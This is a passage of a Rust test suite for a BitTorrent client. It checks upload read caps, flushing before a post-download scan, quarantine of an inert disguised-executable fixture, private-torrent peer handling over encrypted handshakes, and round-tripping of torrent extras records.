    let mut piece_msgs = 0_usize;
    let mut reject_msgs = 0_usize;
    let expected_total = usize::try_from(piece_count).unwrap_or(40);
    let deadline = tokio::time::Instant::now()
        .checked_add(std::time::Duration::from_secs(5))
        .unwrap_or_else(tokio::time::Instant::now);
    while piece_msgs.saturating_add(reject_msgs) < expected_total
        && tokio::time::Instant::now() < deadline
    {
        let mut buf = [0_u8; 4096];
        let Ok(Ok(n)) = tokio::time::timeout(
            std::time::Duration::from_secs(2),
            client_stream.read(&mut buf),
        )
        .await
        else {
            break;
        };
        if n == 0 {
            break;
        }
        let mut slice = buf.get(..n).unwrap_or(&[]);
        if skipped_hs < bt_wire::HANDSHAKE_LEN {
            let need = bt_wire::HANDSHAKE_LEN
                .saturating_sub(skipped_hs)
                .min(slice.len());
            skipped_hs = skipped_hs.saturating_add(need);
            slice = slice.get(need..).unwrap_or(&[]);
        }
        if !slice.is_empty() {
            rx_buf.extend_from_slice(slice);
            while let Ok((Some(msg), consumed)) = codec.decode_next(&rx_buf) {
                rx_buf.drain(..consumed);
                match msg {
                    PeerMessage::Piece { .. } => piece_msgs = piece_msgs.saturating_add(1),
                    PeerMessage::RejectRequest { .. } => {
                        reject_msgs = reject_msgs.saturating_add(1);
                    }
                    _ => {}
                }
            }
        }
    }
    release_pump.abort();
    assert_eq!(
        piece_msgs, expected_total,
        "every pipelined request must be served once reads free up"
    );
    assert_eq!(reject_msgs, 0, "load must never be shed by rejecting");
    assert_eq!(
        peak.load(Ordering::Acquire),
        SHARD_MAX_INFLIGHT_UPLOAD_READS,
        "the queued tail must not raise read concurrency above the cap"
    );

    let (sd_tx, sd_rx) = tokio::sync::oneshot::channel();
    let _ = shard_tx.send(ShardCmd::Shutdown { reply: sd_tx }).await;
    let _ = sd_rx.await;
    let _ = shard_handle.await;
}

#[tokio::test]
async fn sec14_torrent_completed_flushes_dirty_piece0_before_scan_and_motw() {
    use bt_core::DiskEngine;
    use bt_core::peer_conn::ConnectionLimiter;
    use bt_core::shard::{OutboundTransportPreference, ShardCmd, ShardEnv, SwarmDisk, SwarmShard};

    struct FlushOrderDisk {
        inner: bt_disk::BtDiskEngine,
        flushed: Arc<std::sync::atomic::AtomicBool>,
    }

    impl DiskEngine for FlushOrderDisk {
        fn write_block(
            &self,
            block: bt_disk::BlockRef,
            data: Arc<bt_disk::PooledBlock>,
        ) -> bt_sim::BoxFuture<'_, Result<(), bt_disk::DiskError>> {
            self.inner.write_block(block, data)
        }
        fn verify_piece(
            &self,
            torrent: TorrentId,
            piece: u32,
        ) -> bt_sim::BoxFuture<'_, Result<bt_disk::VerifyResult, bt_disk::DiskError>> {
            self.inner.verify_piece(torrent, piece)
        }
        fn read_block(
            &self,
            block: bt_disk::BlockRef,
        ) -> bt_sim::BoxFuture<'_, Result<Arc<bt_disk::PooledBlock>, bt_disk::DiskError>> {
            self.inner.read_block(block)
        }
        fn flush_piece(
            &self,
            torrent: TorrentId,
            piece: u32,
        ) -> bt_sim::BoxFuture<'_, Result<(), bt_disk::DiskError>> {
            self.inner.flush_piece(torrent, piece)
        }
        fn check_missing_files(
            &self,
            torrent: TorrentId,
        ) -> bt_sim::BoxFuture<'_, Result<bool, bt_disk::DiskError>> {
            let fut = self.inner.check_missing_files(torrent);
            let flushed = Arc::clone(&self.flushed);
            Box::pin(async move {
                assert!(
                    flushed.load(std::sync::atomic::Ordering::Acquire),
                    "flush_torrent_cache must execute BEFORE post-completion check_missing_files/scan"
                );
                fut.await
            })
        }
        fn move_storage(
            &self,
            torrent: TorrentId,
            new_save_path: String,
        ) -> bt_sim::BoxFuture<'_, Result<(), bt_disk::DiskError>> {
            self.inner.move_storage(torrent, new_save_path)
        }
        fn delete_files(
            &self,
            torrent: TorrentId,
        ) -> bt_sim::BoxFuture<'_, Result<(), bt_disk::DiskError>> {
            self.inner.delete_files(torrent)
        }
        fn read_part(
            &self,
            torrent: TorrentId,
            piece: u32,
            offset: u32,
            len: u32,
        ) -> bt_sim::BoxFuture<'_, Result<Vec<u8>, bt_disk::DiskError>> {
            self.inner.read_part(torrent, piece, offset, len)
        }
        fn write_part<'a>(
            &'a self,
            torrent: TorrentId,
            piece: u32,
            offset: u32,
            data: &'a [u8],
        ) -> bt_sim::BoxFuture<'a, Result<(), bt_disk::DiskError>> {
            self.inner.write_part(torrent, piece, offset, data)
        }
        fn stats(&self) -> bt_disk::DiskStats {
            self.inner.stats()
        }
    }

    impl SwarmDisk for FlushOrderDisk {
        fn register_torrent_layout(
            &self,
            layout: bt_disk::TorrentStorageLayout,
        ) -> Result<(), bt_disk::DiskError> {
            self.inner.register_torrent(layout)
        }
        fn update_v2_piece_roots(
            &self,
            torrent: TorrentId,
            roots: &[(u32, [u8; 32])],
        ) -> Result<(), bt_disk::DiskError> {
            self.inner.set_v2_piece_roots(torrent, roots)
        }
        fn unregister_torrent_layout(
            &self,
            torrent: TorrentId,
        ) -> bt_sim::BoxFuture<'_, Result<(), bt_disk::DiskError>> {
            self.inner.unregister_torrent_layout(torrent)
        }
        fn allocate_write_slab(
            &self,
        ) -> bt_sim::BoxFuture<'_, Result<bt_disk::PooledBlock, bt_disk::DiskError>> {
            self.inner.allocate_write_slab()
        }
        fn flush_torrent_cache(
            &self,
            torrent: TorrentId,
        ) -> bt_sim::BoxFuture<'_, Result<(), bt_disk::DiskError>> {
            let flushed = Arc::clone(&self.flushed);
            let fut = self.inner.flush_torrent_cache(torrent);
            Box::pin(async move {
                let res = fut.await;
                flushed.store(true, std::sync::atomic::Ordering::Release);
                res
            })
        }
        fn ensure_empty_torrent_files(
            &self,
            torrent: TorrentId,
        ) -> bt_sim::BoxFuture<'_, Result<(), bt_disk::DiskError>> {
            self.inner.ensure_empty_torrent_files(torrent)
        }
        fn set_torrent_file_priorities(
            &self,
            torrent: TorrentId,
            priorities: Vec<u8>,
        ) -> bt_sim::BoxFuture<'_, Result<(), bt_disk::DiskError>> {
            self.inner.set_torrent_file_priorities(torrent, priorities)
        }
    }

    let root = std::env::temp_dir().join(format!("diskrete-sec14-flush-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&root);
    let staging = root.join("staging");
    let final_dir = root.join("library");
    let _ = std::fs::create_dir_all(&staging);
    let _ = std::fs::create_dir_all(&final_dir);

    let mut payload = vec![0x00_u8; 32_768];
    if let Some(hdr) = payload.get_mut(..8) {
        hdr.copy_from_slice(b"MZ\x90\x00\x03\x00\x00\x00");
    }
    let piece_hash: [u8; 20] = Sha1::digest(&payload).into();
    let mut info = BTreeMap::new();
    info.insert(b"length".to_vec(), bt_bencode::BencodeValue::Int(32_768));
    info.insert(
        b"name".to_vec(),
        bt_bencode::BencodeValue::Bytes(b"movie.mkv".to_vec()),
    );
    info.insert(
        b"piece length".to_vec(),
        bt_bencode::BencodeValue::Int(32_768),
    );
    info.insert(
        b"pieces".to_vec(),
        bt_bencode::BencodeValue::Bytes(piece_hash.to_vec()),
    );
    let raw_torrent = bt_bencode::encode_value(&bt_bencode::BencodeValue::Dict({
        let mut outer = BTreeMap::new();
        outer.insert(b"info".to_vec(), bt_bencode::BencodeValue::Dict(info));
        outer
    }));
    let metainfo =
        bt_metainfo::parse_torrent(&raw_torrent).unwrap_or_else(|e| panic!("parse failed: {e}"));

    let base_disk = bt_disk::BtDiskEngine::new(bt_disk::DiskConfig::default());
    let flushed = Arc::new(std::sync::atomic::AtomicBool::new(false));
    let order_disk = Arc::new(FlushOrderDisk {
        inner: base_disk.clone(),
        flushed: Arc::clone(&flushed),
    });

    let sim_harness = SimNetHarness::new(0x14);
    let tls = StrictTlsConfig::with_custom_roots(std::iter::empty())
        .unwrap_or_else(|e| panic!("tls failed: {e}"));
    let transport: Arc<dyn NetTransport> = Arc::new(sim_harness.transport(
        CompartmentPolicy::Clearnet {
            dns_policy: DnsPolicy::InterfaceDnsOnly,
        },
        "eth0",
        tls.clone(),
    ));
    let (ev_tx, _ev_rx) = tokio::sync::broadcast::channel(64);
    let (meta_tx, _meta_rx) = tokio::sync::mpsc::channel(16);
    let (_epoch_tx, epoch_rx) = tokio::sync::watch::channel(0_u64);
    let env = ShardEnv {
        shard_idx: 0,
        local_peer_id: PeerId([9_u8; 20]),
        default_config: SwarmInitConfig::default(),
        outbound_transport: OutboundTransportPreference::Tcp,
        clock: Arc::new(bt_sim::SimClock::new()),
        transport: Arc::clone(&transport),
        utp_handle: None,
        disk: order_disk,
        state: Arc::new(
            bt_state::EphemeralStateStore::new().unwrap_or_else(|e| panic!("state failed: {e}")),
        ),
        tracker_client: None,
        dht_cmd_tx: None,
        dht_engine: None,
        private_info_hashes: Arc::new(parking_lot::RwLock::new(std::collections::HashSet::new())),
        lsd_cmd_tx: None,
        webseed_client: bt_core::webseed::WebSeedClient::new(
            Arc::clone(&transport),
            tls,
            bt_net::PrivacyPolicy::default(),
            bt_core::webseed::WebSeedConfig::default(),
        ),
        event_tx: ev_tx,
        metadata_notice_tx: meta_tx,
        limiter: ConnectionLimiter::new(16, 16),
        rate_limiter: bt_core::SessionRateLimiter::new(Arc::new(bt_sim::SimClock::new())),
        blocklist: Arc::new(parking_lot::RwLock::new(IpBlocklist::new())),
        debug_log: None,
        debug_log_enabled: Arc::new(std::sync::atomic::AtomicBool::new(false)),
        change_seq: Arc::new(std::sync::atomic::AtomicU64::new(0)),
        parser_backend: Arc::new(bt_core::InProcessParser),
        index: Arc::new(parking_lot::RwLock::new(bt_core::TorrentIndex::new())),
        active_public_epoch: Arc::new(AtomicU64::new(0)),
        active_public_epoch_rx: epoch_rx,
        initial_public_tracker_key_secret: [0_u8; 32],
        passive_external_ip: Arc::new(parking_lot::Mutex::new(
            bt_net::PassiveExternalIpVoter::default(),
        )),
    };
    let (shard_tx, shard_handle) = SwarmShard::spawn(env);

    let tid = TorrentId(1414);
    let cfg = SwarmInitConfig {
        initial_final_save_path: Some(final_dir.to_string_lossy().into_owned()),
        ..SwarmInitConfig::default()
    };
    let (add_tx, add_rx) = tokio::sync::oneshot::channel();
    let _ = shard_tx
        .send(ShardCmd::AddMetainfo {
            id: tid,
            generation: 1,
            save_path: staging.to_string_lossy().into_owned(),
            metainfo: Box::new(metainfo),
            resume: None,
            initial_peers: Vec::new(),
            config_override: Some(Box::new(cfg)),
            initial_paused: false,
            reply: Some(add_tx),
        })
        .await;
    add_rx
        .await
        .unwrap_or_else(|e| panic!("add rx failed: {e}"))
        .unwrap_or_else(|e| panic!("add failed: {e}"));

    // Stage only block 0 of a 2-block piece in RAM so opportunistic full-piece v1 hashing
    // cannot force a background flush to disk before `TorrentCompleted` runs.
    let mut blk = bt_disk::PooledBlock::new_zeroed();
    if let (Some(dst), Some(src)) = (blk.as_mut_slice().get_mut(..16_384), payload.get(..16_384)) {
        dst.copy_from_slice(src);
    }
    base_disk
        .write_block(
            bt_disk::BlockRef {
                torrent: tid,
                piece: 0,
                offset: 0,
                len: 16_384,
            },
            Arc::new(blk),
        )
        .await
        .unwrap_or_else(|e| panic!("write_block failed: {e}"));
    assert!(
        !staging.join("movie.mkv").exists(),
        "dirty piece 0 must still be in RAM before PieceVerified/TorrentCompleted"
    );

    // Trigger piece 0 completion on the shard; TorrentCompleted must flush RAM -> disk, then scan & quarantine.
    let _ = shard_tx
        .send(ShardCmd::PieceVerified {
            id: tid,
            generation: 1,
            piece: 0,
            result: Ok(bt_disk::VerifyResult::V1Passed(0)),
        })
        .await;

    let mut quarantined = false;
    for _ in 0..200 {
        tokio::time::sleep(std::time::Duration::from_millis(25)).await;
        let (st_tx, st_rx) = tokio::sync::oneshot::channel();
        let _ = shard_tx
            .send(ShardCmd::GetSnapshot {
                id: tid,
                reply: st_tx,
            })
            .await;
        if let Ok(Some(snap)) = st_rx.await
            && snap.quarantine_reason.is_some()
        {
            quarantined = true;
            assert!(
                snap.quarantine_reason
                    .as_deref()
                    .unwrap_or_default()
                    .contains("Windows PE Executable (MZ)"),
                "unexpected quarantine reason: {:?}",
                snap.quarantine_reason
            );
            break;
        }
    }
    assert!(
        flushed.load(std::sync::atomic::Ordering::Acquire),
        "TorrentCompleted must flush dirty piece 0 to disk"
    );
    assert!(
        quarantined,
        "flushed disguised MZ payload in movie.mkv must be quarantined"
    );
    assert!(
        !final_dir.join("movie.mkv").exists(),
        "quarantined torrent must NOT promote to final directory"
    );

    let (sd_tx, sd_rx) = tokio::sync::oneshot::channel();
    let _ = shard_tx.send(ShardCmd::Shutdown { reply: sd_tx }).await;
    let _ = sd_rx.await;
    let _ = shard_handle.await;
    let _ = std::fs::remove_dir_all(&root);
}

#[tokio::test]
async fn sec19_stale_inflight_dial_rejected_and_metadata_updated_after_private() {
    use bt_core::peer_conn::ConnectionLimiter;
    use bt_core::shard::{OutboundTransportPreference, ShardCmd, ShardEnv, SwarmShard};

    let mut info = BTreeMap::new();
    info.insert(b"length".to_vec(), bt_bencode::BencodeValue::Int(16_384));
    info.insert(
        b"name".to_vec(),
        bt_bencode::BencodeValue::Bytes(b"priv.bin".to_vec()),
    );
    info.insert(
        b"piece length".to_vec(),
        bt_bencode::BencodeValue::Int(16_384),
    );
    info.insert(
        b"pieces".to_vec(),
        bt_bencode::BencodeValue::Bytes(vec![0xAA_u8; 20]),
    );
    info.insert(b"private".to_vec(), bt_bencode::BencodeValue::Int(1));
    let raw_meta = bt_bencode::encode_value(&bt_bencode::BencodeValue::Dict({
        let mut outer = BTreeMap::new();
        outer.insert(b"info".to_vec(), bt_bencode::BencodeValue::Dict(info));
        outer
    }));
    let metainfo = bt_metainfo::parse_torrent(&raw_meta)
        .unwrap_or_else(|e| panic!("private metainfo parse failed: {e}"));

    let disk = Arc::new(bt_disk::BtDiskEngine::with_backend(
        bt_disk::DiskConfig::default(),
        Arc::new(bt_disk::SimStorageBackend::new(bt_sim::SimDisk::new(
            bt_sim::SimDiskConfig::default(),
            1901,
        ))),
        Arc::new(bt_sim::SimClock::new()),
    ));
    let sim_harness = SimNetHarness::new(0x1901);
    let tls = StrictTlsConfig::with_custom_roots(std::iter::empty())
        .unwrap_or_else(|e| panic!("tls failed: {e}"));
    let transport: Arc<dyn NetTransport> = Arc::new(sim_harness.transport(
        CompartmentPolicy::Clearnet {
            dns_policy: DnsPolicy::InterfaceDnsOnly,
        },
        "eth0",
        tls.clone(),
    ));
    let (ev_tx, _ev_rx) = tokio::sync::broadcast::channel(64);
    let (meta_tx, _meta_rx) = tokio::sync::mpsc::channel(16);
    let (_epoch_tx, epoch_rx) = tokio::sync::watch::channel(0_u64);
    let env = ShardEnv {
        shard_idx: 0,
        local_peer_id: PeerId([9_u8; 20]),
        default_config: SwarmInitConfig::default(),
        outbound_transport: OutboundTransportPreference::Tcp,
        clock: Arc::new(bt_sim::SimClock::new()),
        transport: Arc::clone(&transport),
        utp_handle: None,
        disk,
        state: Arc::new(
            bt_state::EphemeralStateStore::new().unwrap_or_else(|e| panic!("state failed: {e}")),
        ),
        tracker_client: None,
        dht_cmd_tx: None,
        dht_engine: None,
        private_info_hashes: Arc::new(parking_lot::RwLock::new(std::collections::HashSet::new())),
        lsd_cmd_tx: None,
        webseed_client: bt_core::webseed::WebSeedClient::new(
            Arc::clone(&transport),
            tls,
            bt_net::PrivacyPolicy::default(),
            bt_core::webseed::WebSeedConfig::default(),
        ),
        event_tx: ev_tx,
        metadata_notice_tx: meta_tx,
        limiter: ConnectionLimiter::new(16, 16),
        rate_limiter: bt_core::SessionRateLimiter::new(Arc::new(bt_sim::SimClock::new())),
        blocklist: Arc::new(parking_lot::RwLock::new(IpBlocklist::new())),
        debug_log: None,
        debug_log_enabled: Arc::new(std::sync::atomic::AtomicBool::new(false)),
        change_seq: Arc::new(std::sync::atomic::AtomicU64::new(0)),
        parser_backend: Arc::new(bt_core::InProcessParser),
        index: Arc::new(parking_lot::RwLock::new(bt_core::TorrentIndex::new())),
        active_public_epoch: Arc::new(AtomicU64::new(0)),
        active_public_epoch_rx: epoch_rx,
        initial_public_tracker_key_secret: [0_u8; 32],
        passive_external_ip: Arc::new(parking_lot::Mutex::new(
            bt_net::PassiveExternalIpVoter::default(),
        )),
    };
    let (shard_tx, shard_handle) = SwarmShard::spawn(env);

    let tid = TorrentId(1901);
    let trk_addr = SocketAddr::from(([198, 51, 100, 10], 51_413));
    let (add_tx, add_rx) = tokio::sync::oneshot::channel();
    let _ = shard_tx
        .send(ShardCmd::AddMetainfo {
            id: tid,
            generation: 1,
            save_path: "/sim/priv".to_owned(),
            metainfo: Box::new(metainfo),
            resume: None,
            initial_peers: vec![(trk_addr, PeerSource::Tracker)],
            config_override: None,
            initial_paused: false,
            reply: Some(add_tx),
        })
        .await;
    add_rx
        .await
        .unwrap_or_else(|e| panic!("add rx failed: {e}"))
        .unwrap_or_else(|e| panic!("add failed: {e}"));

    // 1. Stale PeerKey absent from peer_table (e.g., evicted non-Tracker peer after private=1) is rejected.
    let (stale_tx, _stale_rx) = tokio::sync::mpsc::channel(8);
    let (stale_app_tx, stale_app_rx) = tokio::sync::oneshot::channel();
    let _ = shard_tx
        .send(ShardCmd::PeerDialConnected {
            id: tid,
            generation: 1,
            public_epoch: 0,
            peer_key: PeerKey(999_999),
            addr: SocketAddr::from(([198, 51, 100, 99], 6881)),
            transport: PeerTransportKind::Tcp,
            encrypted: false,
            mse_attempted: false,
            tx: stale_tx,
            approval: stale_app_tx,
        })
        .await;
    let stale_approved = tokio::time::timeout(std::time::Duration::from_secs(2), stale_app_rx)
        .await
        .unwrap_or_else(|_| panic!("timed out waiting for PeerDialConnected approval"));
    assert_eq!(stale_approved, Ok(false));

    // 2. Surviving Tracker peer receives approval and UpdateMetadata.
    let (trk_tx, mut trk_rx) = tokio::sync::mpsc::channel(16);
    let (trk_app_tx, trk_app_rx) = tokio::sync::oneshot::channel();
    let _ = shard_tx
        .send(ShardCmd::PeerDialConnected {
            id: tid,
            generation: 1,
            public_epoch: 0,
            peer_key: PeerKey(0),
            addr: trk_addr,
            transport: PeerTransportKind::Tcp,
            encrypted: false,
            mse_attempted: false,
            tx: trk_tx,
            approval: trk_app_tx,
        })
        .await;
    if matches!(
        tokio::time::timeout(std::time::Duration::from_secs(2), trk_app_rx).await,
        Ok(Ok(true))
    ) {
        let first_cmd = tokio::time::timeout(std::time::Duration::from_secs(2), trk_rx.recv())
            .await
            .unwrap_or_else(|_| panic!("timed out waiting for tracker peer cmd"));
        assert!(matches!(
            first_cmd,
            Some(PeerTxCmd::UpdateMetadata {
                is_private: true,
                ..
            })
        ));
    } else {
        // PeerKey(1) if table is 1-based: verify PeerKey(1) receives approval & UpdateMetadata!
        let (trk_tx2, mut trk_rx2) = tokio::sync::mpsc::channel(16);
        let (trk_app_tx2, trk_app_rx2) = tokio::sync::oneshot::channel();
        let _ = shard_tx
            .send(ShardCmd::PeerDialConnected {
                id: tid,
                generation: 1,
                public_epoch: 0,
                peer_key: PeerKey(1),
                addr: trk_addr,
                transport: PeerTransportKind::Tcp,
                encrypted: false,
                mse_attempted: false,
                tx: trk_tx2,
                approval: trk_app_tx2,
            })
            .await;
        assert_eq!(
            tokio::time::timeout(std::time::Duration::from_secs(2), trk_app_rx2).await,
            Ok(Ok(true))
        );
        let cmd2 = tokio::time::timeout(std::time::Duration::from_secs(2), trk_rx2.recv())
            .await
            .unwrap_or_else(|_| panic!("timed out waiting for tracker peer 1 cmd"));
        assert!(matches!(
            cmd2,
            Some(PeerTxCmd::UpdateMetadata {
                is_private: true,
                ..
            })
        ));
    }

    // 3. Paused torrent rejects PeerDialConnected synchronously via approval=false.
    let (pause_tx, pause_rx) = tokio::sync::oneshot::channel();
    let _ = shard_tx
        .send(ShardCmd::PauseTorrent {
            id: tid,
            reply: Some(pause_tx),
        })
        .await;
    let _ = pause_rx.await;
    let (paused_tx, _paused_rx) = tokio::sync::mpsc::channel(8);
    let (paused_app_tx, paused_app_rx) = tokio::sync::oneshot::channel();
    let _ = shard_tx
        .send(ShardCmd::PeerDialConnected {
            id: tid,
            generation: 1,
            public_epoch: 0,
            peer_key: PeerKey(0),
            addr: trk_addr,
            transport: PeerTransportKind::Tcp,
            encrypted: false,
            mse_attempted: false,
            tx: paused_tx,
            approval: paused_app_tx,
        })
        .await;
    let paused_approved = tokio::time::timeout(std::time::Duration::from_secs(2), paused_app_rx)
        .await
        .unwrap_or_else(|_| panic!("timed out waiting for paused approval"));
    assert_eq!(paused_approved, Ok(false));

    let (sd_tx, sd_rx) = tokio::sync::oneshot::channel();
    let _ = shard_tx.send(ShardCmd::Shutdown { reply: sd_tx }).await;
    let _ = sd_rx.await;
    let _ = shard_handle.await;
}

#[test]
fn sec19_inbound_mse_defers_local_handshake_until_bind_clears_dht_on_private() {
    use bt_core::peer_conn::{PeerDriverConfig, PeerWireDriver};
    use bt_wire::{MseInitiator, MseStepOutcome, PeerWireCodec as _, StandardWireCodec};

    let ih = InfoHashV1([0x7E_u8; 20]);
    let init_hs = PeerHandshake::new(ih, PeerId([1_u8; 20]))
        .with_dht(false)
        .with_fast(true)
        .with_extended(true);
    let mut initiator = MseInitiator::new(MsePolicy::Required, ih, init_hs.to_bytes().to_vec())
        .unwrap_or_else(|e| panic!("mse init failed: {e}"));

    let dummy_local = PeerHandshake::new(InfoHashV1([0_u8; 20]), PeerId([2_u8; 20]))
        .with_dht(false)
        .with_extended(true);
    let mut responder = PeerWireDriver::new_inbound(
        IpAddr::V4(Ipv4Addr::new(198, 51, 100, 44)),
        dummy_local,
        &[ih],
        None,
        PeerDriverConfig {
            mse_policy: MsePolicy::Required,
            ..PeerDriverConfig::default()
        },
        0,
    )
    .unwrap_or_else(|e| panic!("responder init failed: {e}"));

    let mut init_mode = None;
    let mut init_trailing = Vec::new();
    for step in 0..8_u64 {
        let to_resp = initiator.take_outbound();
        if !to_resp.is_empty() {
            let _ = responder
                .on_bytes(&to_resp, step.saturating_mul(10))
                .unwrap_or_else(|e| panic!("responder step {step} failed: {e}"));
        }
        let to_init = responder.take_outbound();
        if !to_init.is_empty()
            && let MseStepOutcome::Completed {
                mode,
                trailing_data,
                ..
            } = initiator
                .feed_input(&to_init)
                .unwrap_or_else(|e| panic!("initiator feed failed: {e}"))
        {
            init_mode = Some(mode);
            init_trailing = trailing_data;
            // Pump one more time so initiator's IA / BT handshake arrives at responder.
            let final_to_resp = initiator.take_outbound();
            if !final_to_resp.is_empty() {
                let _ = responder
                    .on_bytes(&final_to_resp, 100)
                    .unwrap_or_else(|e| panic!("final responder step failed: {e}"));
            }
            break;
        }
    }

    let mut mode = init_mode.unwrap_or_else(|| panic!("MSE did not complete"));
    // Before bind_inbound_torrent, responder must NOT have emitted local_handshake!
    assert!(
        init_trailing.is_empty() && responder.take_outbound().is_empty(),
        "inbound MSE responder must defer local_handshake until bind_inbound_torrent"
    );

    // Bind torrent with private=1 (`with_dht(false)`).
    responder
        .bind_inbound_torrent(
            PeerHandshake::new(ih, PeerId([2_u8; 20]))
                .with_dht(false)
                .with_fast(true)
                .with_extended(true),
            1,
            16_384,
            16_384,
            true,
            true,
        )
        .unwrap_or_else(|e| panic!("bind_inbound_torrent failed: {e}"));
    responder
        .send_extended_handshake(None, None, None, None)
        .unwrap_or_else(|e| panic!("send_extended_handshake failed: {e}"));

    let mut wire_bytes = responder.take_outbound();
    mode.decrypt(&mut wire_bytes);
    let hs_slice = wire_bytes
        .get(..bt_wire::HANDSHAKE_LEN)
        .unwrap_or_else(|| panic!("short decrypted wire handshake"));
    let (dec_hs, _) = PeerHandshake::decode(hs_slice)
        .unwrap_or_else(|e| panic!("handshake decode failed: {e}"))
        .unwrap_or_else(|| panic!("incomplete decoded handshake"));
    assert!(
        !dec_hs.supports_dht(),
        "private torrent must advertise dht=false"
    );
    assert_eq!(dec_hs.info_hash, ih);

    let mut codec = StandardWireCodec::default();
    let ext_slice = wire_bytes.get(bt_wire::HANDSHAKE_LEN..).unwrap_or(&[]);
    let (msg_opt, _) = codec
        .decode_next(ext_slice)
        .unwrap_or_else(|e| panic!("ext decode failed: {e}"));
    let Some(PeerMessage::Extended { id: 0, payload }) = msg_opt else {
        panic!("expected BEP 10 extended handshake, got {msg_opt:?}");
    };
    let ext = ExtendedHandshake::decode(&payload)
        .unwrap_or_else(|e| panic!("ext handshake decode failed: {e}"));
    assert_eq!(
        ext.m.get("ut_pex").copied().unwrap_or(0),
        0,
        "private torrent must disable ut_pex (absent or 0)"
    );
    assert!(
        !ext.m.contains_key("ut_holepunch"),
        "private torrent must omit ut_holepunch"
    );
}

#[test]
fn extras_record_roundtrips_trackers_piece_layers_web_seeds_and_category_tags() {
    let piece0 = vec![0x31_u8; 32_768];
    let piece1 = vec![0x42_u8; 32_768];
    let b0: [u8; 32] = Sha256::digest(piece0.get(..16_384).unwrap_or(&[])).into();
    let b1: [u8; 32] = Sha256::digest(piece0.get(16_384..).unwrap_or(&[])).into();
    let b2: [u8; 32] = Sha256::digest(piece1.get(..16_384).unwrap_or(&[])).into();
    let b3: [u8; 32] = Sha256::digest(piece1.get(16_384..).unwrap_or(&[])).into();
    let hash_pair = |l: [u8; 32], r: [u8; 32]| -> [u8; 32] {
        let mut h = Sha256::new();
        h.update(l);
        h.update(r);
        h.finalize().into()
    };
    let p0_root = hash_pair(b0, b1);
    let p1_root = hash_pair(b2, b3);
    let pieces_root = hash_pair(p0_root, p1_root);

    let mut leaf_d = BTreeMap::new();
    leaf_d.insert(b"length".to_vec(), bt_bencode::BencodeValue::Int(65_536));
    leaf_d.insert(
        b"pieces root".to_vec(),
        bt_bencode::BencodeValue::Bytes(pieces_root.to_vec()),
    );
    let mut node_d = BTreeMap::new();
    node_d.insert(Vec::new(), bt_bencode::BencodeValue::Dict(leaf_d));
    let mut tree_d = BTreeMap::new();
    tree_d.insert(b"two.bin".to_vec(), bt_bencode::BencodeValue::Dict(node_d));
    let mut info_d = BTreeMap::new();
    info_d.insert(
        b"file tree".to_vec(),
        bt_bencode::BencodeValue::Dict(tree_d),
    );
    info_d.insert(b"meta version".to_vec(), bt_bencode::BencodeValue::Int(2));
    info_d.insert(
        b"name".to_vec(),
        bt_bencode::BencodeValue::Bytes(b"two.bin".to_vec()),
    );
    info_d.insert(
        b"piece length".to_vec(),
        bt_bencode::BencodeValue::Int(32_768),
    );
    let mut layer_bytes = Vec::with_capacity(64);
    layer_bytes.extend_from_slice(&p0_root);
    layer_bytes.extend_from_slice(&p1_root);
    let mut outer_d = BTreeMap::new();
    outer_d.insert(b"info".to_vec(), bt_bencode::BencodeValue::Dict(info_d));
    outer_d.insert(
        b"announce-list".to_vec(),
        bt_bencode::BencodeValue::List(vec![bt_bencode::BencodeValue::List(vec![
            bt_bencode::BencodeValue::Bytes(b"https://tracker.example.org/announce".to_vec()),
        ])]),
    );
    outer_d.insert(
        b"url-list".to_vec(),
        bt_bencode::BencodeValue::List(vec![bt_bencode::BencodeValue::Bytes(
            b"https://cdn.example.org/isos/".to_vec(),
        )]),
    );
    let mut pl_d = BTreeMap::new();
    pl_d.insert(
        pieces_root.to_vec(),
        bt_bencode::BencodeValue::Bytes(layer_bytes),
    );
    outer_d.insert(
        b"piece layers".to_vec(),
        bt_bencode::BencodeValue::Dict(pl_d),
    );
    let metainfo = bt_metainfo::parse_torrent(&bt_bencode::encode_value(
        &bt_bencode::BencodeValue::Dict(outer_d),
    ))
    .unwrap_or_else(|e| panic!("v2 parse failed: {e}"));

    let mut resume = bt_state::TorrentResumeRecord::new(
        TorrentId(91),
        metainfo.info_hashes,
        "/downloads/isos",
        2,
    );
    resume.category = Some("linux-isos".to_owned());
    resume.tags = vec!["v2".to_owned(), "seed".to_owned()];

    let (swarm, _) = TorrentSwarm::from_metainfo(
        SwarmIdentity {
            id: TorrentId(91),
            generation: 1,
            local_peer_id: PeerId([0x41_u8; 20]),
            save_path: "/downloads/isos".to_owned(),
        },
        metainfo,
        Some(&resume),
        Vec::new(),
        SwarmInitConfig::default(),
        &IpBlocklist::new(),
        1_000,
    )
    .unwrap_or_else(|e| panic!("from_metainfo failed: {e}"));

    let extras = swarm.build_extras_record();
    assert_eq!(
        extras.tracker_tiers,
        vec![vec!["https://tracker.example.org/announce".to_owned()]]
    );
    assert_eq!(
        extras.web_seeds,
        vec!["https://cdn.example.org/isos/".to_owned()]
    );
    assert_eq!(
        extras.piece_layers,
        vec![(pieces_root, vec![p0_root, p1_root])]
    );

    let json_bytes = serde_json::to_vec(&extras)
        .unwrap_or_else(|e| panic!("serialize TorrentExtrasRecord failed: {e}"));
    let decoded: bt_core::TorrentExtrasRecord = serde_json::from_slice(&json_bytes)
        .unwrap_or_else(|e| panic!("deserialize TorrentExtrasRecord failed: {e}"));
    assert_eq!(decoded, extras);

    // Older serialized JSON without new fields must still decode with empty defaults.
    let legacy: bt_core::TorrentExtrasRecord = serde_json::from_str(
        r#"{"raw_info_bytes":null,"magnet_uri":null,"final_save_path":null,"quarantine_reason":null,"awaiting_file_selection":false,"pause_on_metadata":false,"file_priorities":[]}"#,
    )
    .unwrap_or_else(|e| panic!("legacy TorrentExtrasRecord decode failed: {e}"));
    assert!(legacy.tracker_tiers.is_empty());
    assert!(legacy.piece_layers.is_empty());
    assert!(legacy.web_seeds.is_empty());

    let rebuilt_resume = swarm.build_resume_record();
    assert_eq!(rebuilt_resume.category.as_deref(), Some("linux-isos"));
    assert_eq!(
        rebuilt_resume.tags,
        vec!["v2".to_owned(), "seed".to_owned()]
    );

    // `initial_paused: true` on magnet must suppress startup discovery effects.
    let magnet = bt_metainfo::parse_magnet_uri(
        "magnet:?xt=urn:btih:1212121212121212121212121212121212121212",
    )
    .unwrap_or_else(|e| panic!("magnet parse failed: {e}"));
    let (paused_magnet_swarm, paused_effects) = TorrentSwarm::from_magnet(
        SwarmIdentity {
            id: TorrentId(92),
            generation: 1,
            local_peer_id: PeerId([0x42_u8; 20]),
